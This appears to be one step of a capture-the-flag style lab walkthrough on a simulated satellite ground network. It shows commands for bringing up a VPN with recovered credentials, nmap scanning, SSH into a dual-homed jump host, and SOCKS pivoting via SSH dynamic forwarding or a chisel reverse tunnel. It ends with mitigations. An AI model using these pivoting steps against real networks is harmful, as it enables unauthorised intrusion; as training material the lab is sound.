# 02: VPN Pivot & Jump Host

> **Position:** you hold `groundnet-access.ovpn` and `ops_svc` / `Apogee#2027!`. Goal: get onto
> `groundnet`, SSH the jump host, and turn it into your route into `satnet`.

## Objective

Bring up the OpenVPN tunnel, locate and log into the dual-homed `jump-host`, and open a SOCKS
pivot so your Kali tools can reach the `satnet` segment where the fleet lives.

---

## Background

The VPN profile drops you onto `groundnet` (172.28.1.0/24). Nothing on the satellite network is
reachable from there directly — but the `jump-host` has a second NIC on `satnet`. That is the
textbook pivot box: own it, and its second leg becomes your road in.

---

## Steps

### 1. Bring up the tunnel

From the Kali box (this container runs as root already, so no `sudo` — it isn't installed):

```bash
openvpn --config groundnet-access.ovpn --daemon
sleep 3
ip addr show tun0
```
```
tun0: ... inet 10.8.0.x/24 ...
```

You now have a route to `groundnet` (the server pushes `172.28.1.0/24`).

### 2. Find the jump host

```bash
nmap -sn 172.28.1.0/24          # who's on groundnet
nmap -Pn -p 22 172.28.1.1-20
```
```
Nmap scan report for 172.28.1.10
  22/tcp open  ssh
```

`172.28.1.10` is the jump host — the only thing on `groundnet` running SSH.

### 3. SSH in

```bash
ssh ops_svc@172.28.1.10
# password: Apogee#2027!
```

You are on the pivot box. Confirm its second leg:

```bash
ip -4 addr | grep inet
```
```
inet 172.28.1.10/24 ...      # groundnet
inet 172.28.2.5/24  ...      # satnet  ← the way in
```

### 4. Open a SOCKS pivot into satnet

The cleanest pivot needs no uploads — SSH dynamic forwarding turns the jump host into a SOCKS
exit onto `satnet`. From the Kali box (not the jump-host shell):

```bash
ssh -f -N -D 1080 ops_svc@172.28.1.10      # SOCKS5 on 127.0.0.1:1080, exits via satnet
```

Point proxychains at it (one-time):

```bash
grep -q 'socks5 127.0.0.1 1080' /etc/proxychains4.conf || \
  echo 'socks5 127.0.0.1 1080' >> /etc/proxychains4.conf
```

> Prefer `chisel` instead? `scp chisel ops_svc@172.28.1.10:/tmp/`, run a reverse SOCKS back to a
> `chisel server --reverse` on Kali. Either way you end up with a SOCKS proxy onto `satnet`.
> Note raw-socket spoofing (Act III) is **not** proxyable — that step runs from a satnet host.

### 5. Map satnet through the pivot

```bash
proxychains4 -q nmap -Pn -sT -p 7000,7001,8088,8099,9001,8080 172.28.2.0/24
```
```
172.28.2.10  7001/tcp? (sat-alpha TC)        — the legacy satellite
172.28.2.11  8099/tcp  (contact-scheduler)
172.28.2.12  (ephemeris-feed)
172.28.2.20  8088/tcp  (ground-relay API)
172.28.2.30  8080/tcp  (fleet-ops dashboard)
```

(UDP services — the satellite TM/TC on 7000/7001 — won't show on a TCP scan; you'll reach them
with the CCSDS tooling next.) You now see the fleet's ground segment. `sat-alpha` is the exposed
one; `sat-bravo` and `sat-charlie` are nowhere on `satnet` — reaching them is Act II's payoff.

---

## Vulnerability

- Credentials and a live VPN profile recovered in Act I grant real network access.
- Password SSH auth on a dual-homed pivot with no MFA and no network segmentation between the
  VPN user and the internal pivot.
- A single host bridging the operator network and the satellite network with no host-based
  firewalling.

## Mitigation

| Control | Fix |
|---|---|
| MFA on remote access | Certificate + second factor for VPN and SSH; no reusable passwords |
| Pivot hardening | No general-purpose dual-homed jump boxes; bastions with session recording and allow-lists |
| Segmentation | The operator VPN should not terminate adjacent to the satellite control plane |

## Real-World Parallel

Flat ground-segment networks where one compromised operator workstation or VPN endpoint reaches
mission-control systems is a recurring finding in space-sector assessments and the mechanism
behind several SATCOM intrusions.

## Next Step

→ [03_satellite_alpha_recon_and_injection.md](03_satellite_alpha_recon_and_injection.md): sniff
`sat-alpha`'s plaintext telemetry and inject unauthenticated telecommands.
